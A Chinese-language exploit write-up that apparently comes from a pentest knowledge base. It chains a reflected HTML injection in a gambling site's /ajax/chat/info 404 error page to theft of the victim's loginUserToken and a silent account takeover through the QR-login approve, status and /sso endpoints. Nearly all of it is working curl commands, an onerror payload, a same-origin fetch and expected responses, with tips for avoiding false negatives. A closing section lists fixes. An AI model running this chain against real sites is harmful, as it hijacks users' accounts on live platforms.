# 白标博彩站 /ajax/chat/info 404 错误页反射型 HTML 注入 → loginUserToken 泄露 → QR 静默接管

适用面：白标博彩/交易所前台，存在 `/ajax/chat/info` 这类"按 id 查对象、查不到就回 404 + 文本"的 REST 端点，
且全局由统一异常处理器按 `Accept` 协商决定响应格式。只要 text/html 分支不做 HTML 转义、又缺 nosniff/CSP，
就能把错误消息里的任意参数变成同源脚本执行点。

## 0. 结论链（每一环都要单独对账）

```
受害者已登录 + 打开一条构造 URL
  → /ajax/chat/info 404 text/html 分支未转义 receiverCustomerId（脚本在同源执行）
  → 同源 fetch('/ajax/token') 拿到本人 loginUserToken（LT）
  → POST /ajax/qr-login/token/{T}/approve 用该 LT 批准验证者的 QR token（不校验 LT 归属）
  → 匿名 GET .../status 拿到 redirectURL=/sso/<LT>?byQR=true
  → 全新 cookie jar GET 该 URL → 307 + Set-Cookie: SessionId
  → GET /ajax/current-customer 回受害者身份 → 账号接管
```

前置条件：
- 目标可达；自控一个玩家账号（用于登录、验证者侧 QR token 与 approve 调用）。
- 受害者处于登录态。匿名访问 `/ajax/chat/info` 返回 `401 {"errorCode":"UNAUTHORIZED"}`，因此该反射位对匿名者无意义
  —— 但这不削弱利用：攻击者只需要"受害者已登录 + 点开链接"。
- 受害者用浏览器顶层导航（默认 Accept 含 text/html）。SPA 内部 fetch 通常带 `Accept: application/json`，
  不会走 HTML 分支，这一点既是利用限制，也是最常见的假阴性来源。

## 1. 基线：确认端点存在且要求登录

```bash
curl -sS -D - 'https://<TARGET>/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=AAAA' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
# 期望 401 JSON：{"errorCode":"UNAUTHORIZED",...}（未登录）
```

## 2. 建立受害者上下文（实验室用自控号；实战就是受害者本身）

```bash
curl -sS -c victim.jar -b victim.jar -X PUT 'https://<TARGET>/ajax/login' \
  -H 'Content-Type: application/json' \
  -d '{"mode":"NAME","account":"<ACCOUNT>","password":"<REDACTED>"}'
# 200 Set-Cookie: SessionId=<SESSION_ID>; HttpOnly; SameSite=Lax
# body {"customerId":"<CID>","name":"<ACCOUNT>","type":"PLAYER"}
```

## 3. 核心：带浏览器式 Accept 触发反射

```bash
PAYLOAD='%3Cimg%20src%3Dx%20onerror%3D%22document.title%3D%27st258%27%22%3E'
curl -sS -D - -b victim.jar \
  "https://<TARGET>/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=${PAYLOAD}" \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
```

实测响应形态：

```
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=utf-8
Content-Length: 149
（无 X-Content-Type-Options / 无 Content-Security-Policy / 无 X-Frame-Options）

<html><body><h1>NOT_FOUND</h1><p>customer not found, id=<img src=x onerror="document.title='st258'"></p><p>id: <TRACE_ID></p></body></html>
```

判据：
- 404 但 `Content-Type: text/html`；
- payload 在 `<p>` 内**逐字节**出现（`<`、`"`、`'` 均未转义）；
- 无 `X-Content-Type-Options: nosniff`、无 `Content-Security-Policy`、无 `X-Frame-Options`。

## 4. 负控：Accept 协商分叉（必须做，否则会误判"已修复"）

```bash
curl -sS -D - -b victim.jar \
  "https://<TARGET>/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=${PAYLOAD}" \
  -H 'Accept: application/json'
# 期望 404 + Content-Type: application/json
# {"id":"<TRACE_ID>","errorCode":"NOT_FOUND","message":"customer not found, id=<img src=x onerror=\"document.title='st258'\">"}
```

同一 URL、同一参数，仅 Accept 不同 → 一个进 HTML 上下文、一个进 JSON 上下文。
**历史扫描报告互相矛盾（一处判存在、一处判不存在）通常就是这两条分支各测了一次。**
注意 JSON 分支里 payload 虽也在 message 里，但不会被解析为 HTML，不能据此定 XSS。

## 5. 执行确证：浏览器顶层导航

在无头/真实浏览器打开：

```
https://<TARGET>/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=%3Cimg%20src%3Dx%20onerror%3D%22document.title%3D%27st258%27%22%3E
```

- HTTP 状态 404 不影响渲染；
- 期望 `document.title === 'st258'`，`document.contentType === 'text/html'`；
- 说明脚本在 `https://<TARGET>` 源内执行，而非仅"回显了字符串"。

## 6. 同源读取 loginUserToken

HttpOnly 只保护 Cookie，不保护以 JSON 返回的 LT：

```js
await (await fetch('/ajax/token', {credentials:'same-origin'})).json()
// → {"token":"<LT>"}
```

## 7. 接 QR 扫码登录链（详见同库 QR 三端点条目）

```bash
# 7.1 匿名创建 QR token（验证者侧）
curl -sS -c atk.jar -b atk.jar -X POST 'https://<TARGET>/ajax/qr-login/token' \
  -H 'Content-Type: application/json' -d '{}'
# → {"token":"<QR_T>", ...}

# 7.2 用被劫持的 LT 批准它（approve 不校验 LT 归属）
curl -sS -i -b atk.jar -X POST "https://<TARGET>/ajax/qr-login/token/<QR_T>/approve" \
  -H 'Content-Type: application/json' \
  -d '{"loginUserToken":"<LT>"}'
# → 204 No Content

# 7.3 匿名（全新 visitor，非创建者）读 status
curl -sS "https://<TARGET>/ajax/qr-login/token/<QR_T>/status"
# → {"status":"LOGIN_APPROVED","redirectURL":"/sso/<LT>?byQR=true"}

# 7.4 全新 cookie jar 兑换会话
curl -sS -c jar2.txt -b jar2.txt -D - 'https://<TARGET>/sso/<LT>?byQR=true'
# → 307；Set-Cookie: SessionId=<NEW_SESSION>; HttpOnly; SameSite=Lax

# 7.5 对账身份
curl -sS -b jar2.txt 'https://<TARGET>/ajax/current-customer'
# → {"currentCustomer":{"customerId":"<受害者CID>","name":"<受害者>","type":"PLAYER",...}}
```

票据一次性：/sso 只能兑换一次，顺序错/重复请求都会得到 INVALID，需整轮重来。

## 8. 判据汇总

| 环节 | 成立判据 |
|---|---|
| 反射位 | 浏览器式 Accept → 404 text/html，payload 零转义在 HTML 上下文 |
| 非误报 | Accept: application/json → JSON 信封（排除 WAF/代理干扰，证明分叉在协商） |
| 执行 | 浏览器 title/contentType 变化，脚本在同源执行 |
| 凭据 | 同源 fetch /ajax/token 返回 LT |
| 接管 | /sso 换出 SessionId，/ajax/current-customer 回受害者身份 |

任何一环缺失只能写"潜在"：例如只证明回显 → 反射型输出编码缺失（未定级为接管）；
拿不到 LT → 只能证明镜像端点无归属校验，不能证明真实接管。

## 9. 常见失败原因

1. 用 curl 默认 `Accept: */*` 或不带 Accept 直接测 → 落到 JSON 分支，得出"无反射"的假阴性。
2. 匿名测试该端点 → 401，误以为"接口不可达/已修"；必须带有效会话。
3. 只看 body 有尖括号就定 XSS → 未验证浏览器是否真执行、响应是否真的 text/html。
4. 用受害者自己的会话做 approve（正常链路）→ 无法证明 LT 归属校验缺失。
5. 重复访问 /sso 或先读 status 再 approve → 一次性票据被烧，整轮作废。
6. 中间有 CDN/WAF 时按 UA/IP 下发挑战页 → 先确认拿到的确实是目标 JSON/HTML，而不是拦截页。

## 10. 修复方向

- 统一异常处理器对 text/html 分支做 HTML 实体转义，或对 `/ajax/**` 一律返回 JSON；
- 全站补 `X-Content-Type-Options: nosniff`，对错误页加严格 CSP；
- `/ajax/token` 不向同源脚本裸返 LT（或改为短时一次性、绑定 approve 一次性消费）；
- QR approve 校验 LT 与调用者会话、QR token 的关系；status 仅允许创建者读取；/sso 票据一次性且不入 URL query。